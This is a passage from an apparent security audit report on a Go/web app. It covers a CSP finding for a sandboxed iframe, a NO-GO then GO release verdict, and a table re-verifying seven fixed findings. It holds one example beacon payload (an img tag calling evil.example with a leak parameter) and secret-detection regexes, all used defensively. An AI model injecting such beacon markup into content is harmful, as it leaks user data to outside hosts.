**Make `SandboxedArtifactFrame` `srcDoc` CSP Self-Contained**

- **Location**: [`web/src/components/SandboxedArtifactFrame.tsx:27-33`](../../web/src/components/SandboxedArtifactFrame.tsx#L27-L33)
- **Detail**: Under the Go server's HTTP `Content-Security-Policy` header, `<iframe sandbox="" srcDoc={content}>` inherits `img-src 'self' data:` and blocks `<img src="https://evil.example/beacon?leak=1">` because its origin is opaque (`null`). However, if rendered under a dev server or environment without the Go CSP header, `sandbox=""` alone blocks scripts/DOM access but not remote `<img>` beacons.
- **Remediation**: Prepend `<meta http-equiv="Content-Security-Policy" content="default-src 'none'; style-src 'unsafe-inline'; img-src data:;">` inside `srcDoc` (with `<meta>` defense-in-depth) so beacon blocking holds unconditionally.

---

## 4. Final CISO Verdict

**VERDICT: NO-GO**

All 12 red-team test suites (`RT-01`–`RT-12`), all 24 egress truth-table rows (72 cases), pure-Go `CGO_ENABLED=0` compilation, append-only SQL invariants (`N-04`/`D-18`), and repository hygiene (`N-07`/`N-08`) pass cleanly. However, release is blocked until the following 3 findings are resolved and re-verified:

1. **`SEC-01` (BLOCKER)**: Deny `file-read*` on `<DataDir>` (allowing only `InstallDir`, `StateDir`, `TempDir`, and non-overlapping `ReadScopes`) inside macOS `sandbox-exec` (`internal/osx/process_unix.go`, `internal/plugins/host.go`).
2. **`SEC-02` (MAJOR)**: Fix `cmd/zoorompt/runtime.go` LLM adapter double-egress context loss (`gradeLLMAdapter` / `analyseLLMAdapter` / `pluginLLMAdapter`) and wire `gate.Redactor = &plugins.HostRedactorAdapter{Host: pluginHost}` (plus accurate `handlers_system.go` redactor capability detection).
3. **`SEC-03` (MAJOR)**: Make `private/` segment containment and exclusion case-insensitive (`strings.EqualFold`) across `internal/osx/osx.go`, `internal/diff`, `internal/runners`, `internal/engine`, `internal/grade`, `internal/tutorial`, and `internal/publish` for macOS APFS safety.

---

## 5. Re-Verification Addendum (2026-12-23)

All 7 findings (`SEC-01` through `SEC-07`) from the initial QA-2 audit were independently re-verified via source inspection, live macOS Seatbelt kernel execution, pure-Go binary verification, and full race-enabled Go & Web test suites.

### 5.1 Finding Disposition Table

| ID | Original Severity | Verification Evidence | Disposition |
|---|---|---|---|
| **SEC-01** | **BLOCKER** (`V-14`) | [`internal/osx/process_unix.go:47-124`](../../internal/osx/process_unix.go#L47-L124) & [`internal/plugins/host.go:1132-1141`](../../internal/plugins/host.go#L1132-L1141): `DataDir` passed to `osx.PluginSandboxConfig`; `BuildPluginSandboxProfile` emits `(deny file-read* (subpath <raw/canon DataDir>))` before carving out `InstallDir`, `StateDir`, `TempDir`, and `ReadScopes`. Live macOS `/usr/bin/sandbox-exec` kernel test confirmed `session.json` -> `DENIED_EPERM`, sibling `state/local-only` -> `DENIED_EPERM`, `install/` -> `ALLOWED`, active `state/shareable/` -> `ALLOWED`. `internal/osx/osx_test.go` passes. | **RESOLVED (PASS)** |
| **SEC-02** | **MAJOR** (`V-17b`) | [`cmd/zoorompt/runtime.go:108,283,310,337,363`](../../cmd/zoorompt/runtime.go#L108): `gate.Redactor = &plugins.HostRedactorAdapter{Host: pluginHost}` wired; `PreAuthorized: true` (`json:"-"`) set exclusively on the 4 domain-pre-authorized adapters (`grade`/`review`/`analyse`/`plugin`), verified via repo-wide grep; [`internal/runners/claudeapi.go:486-490`](../../internal/runners/claudeapi.go#L486-L490) & [`internal/runners/openai.go:490-494`](../../internal/runners/openai.go#L490-L494) still enforce defense-in-depth `egress.ScanSecrets` (INF-15); [`internal/api/handlers_system.go:154-174`](../../internal/api/handlers_system.go#L154-L174) verifies active installed redactor plugins in Store without false-positiving on `*plugins.HostRedactorAdapter`. | **RESOLVED (PASS)** |
| **SEC-03** | **MAJOR** (`V-16`) | Verified APFS case-insensitive `strings.EqualFold(..., "private")` across `internal/osx`, `internal/diff`, `internal/runners`, `internal/engine`, `internal/grade`, `internal/tutorial`, and `internal/publish`; `TestContainPathBlocksTraversalSymlinksAndPrivate` confirms `Private/secret.txt` returns `ErrPrivatePathRefused`. *(Non-blocking residual nit: [`internal/analyse/claims.go:516`](../../internal/analyse/claims.go#L516) `sanitizeEditPath` still checks `seg == "private"`, but downstream `diff.ImportInlineFiles` is case-insensitive and blocks/excludes `Private/` before persistence — zero bypass.)* | **RESOLVED (PASS)** |
| **SEC-04** | **MINOR** (`V-17`, `V-17b`) | [`internal/publish/github.go:629-656,881-918`](../../internal/publish/github.go#L629-L656) enforces TLS 1.2+, `Proxy: nil`, redirect refusal, and HTTPS-only for non-loopback `BaseURL`; [`internal/backup/drive.go:126`](../../internal/backup/drive.go#L126) enforces `Proxy: nil`; [`internal/sync/remote.go:49-51`](../../internal/sync/remote.go#L49-L51) rejects non-loopback Postgres connections with `cfg.TLSConfig == nil`. | **RESOLVED (PASS)** |
| **SEC-05** | **MINOR** (`V-17b`) | [`internal/osx/process_unix.go:23-32`](../../internal/osx/process_unix.go#L23-L32) & [`process_other.go:10`](../../internal/osx/process_other.go#L10) implement `osx.TerminateProcess`; repo grep confirms **ZERO** `"syscall"` imports or `syscall.` references in `internal/` outside `internal/osx/`. | **RESOLVED (PASS)** |
| **SEC-06** | **MINOR** (`V-09`) | [`.githooks/pre-commit:24`](../../.githooks/pre-commit#L24) updated with `AGE-SECRET-KEY-1[0-9A-Z]{20,}` and `postgres(ql)?://[^:@/[:space:]]+:[^@/[:space:]]+@`; executable (`-rwxr-xr-x`). | **RESOLVED (PASS)** |
| **SEC-07** | **MINOR** (`V-11`) | [`web/src/components/SandboxedArtifactFrame.tsx:16-25`](../../web/src/components/SandboxedArtifactFrame.tsx#L16-L25) prepends `<meta http-equiv="Content-Security-Policy" content="default-src 'none'; style-src 'unsafe-inline'; img-src data:;">` inside `srcDoc`; verified present in rebuilt `web/dist/` and synced `internal/webui/dist/assets/index-BYqw77lW.js`; `web/` Vitest suite 30/30 PASS. | **RESOLVED (PASS)** |

### 5.2 Re-Verification Command Evidence
- **Pure-Go Build & Dynamic Libs (`V-07`, `N-06`)**:
  - `CGO_ENABLED=0 go build -o /tmp/zoorompt-qa2-reverify ./cmd/zoorompt && go version -m /tmp/zoorompt-qa2-reverify | grep CGO_ENABLED=0 && otool -L /tmp/zoorompt-qa2-reverify && rm -f /tmp/zoorompt-qa2-reverify` -> **PASS** (`build CGO_ENABLED=0`; Apple system libs only: `libSystem.B.dylib`, `libresolv.9.dylib`, `CoreFoundation`, `Security`; temp binary cleaned up).
- **Race-Enabled Go Test Suites (`-race -count=1`)**:
  - `internal/osx` (2.30s), `internal/plugins` (10.67s), `internal/publish` (8.40s), `internal/sync` (21.64s), `internal/backup` (19.69s), `internal/runners` (13.24s), `internal/api` (20.18s), `internal/diff` (6.55s), `cmd/zoorompt` (6.74s) -> **ALL PASS**.
  - Regression check: `internal/egress` (2.00s), `internal/capture` (4.42s), `internal/grade` (2.86s), `internal/review` (4.82s), `internal/analyse` (7.79s), `internal/engine` (7.31s), `internal/tutorial` (7.17s), `internal/store` (4.59s) -> **ALL PASS**.
- **Web Unit Tests**:
  - `cd web && npm test -- --run` -> **PASS** (2 test files, 30/30 tests).

### 5.3 Updated Check Status & Final Verdict
- **Checks `V-07` through `V-17b`**: **12 / 12 PASS** (0 BLOCKER, 0 MAJOR, 0 open MINOR).
- **UPDATED CISO VERDICT**: **GO**

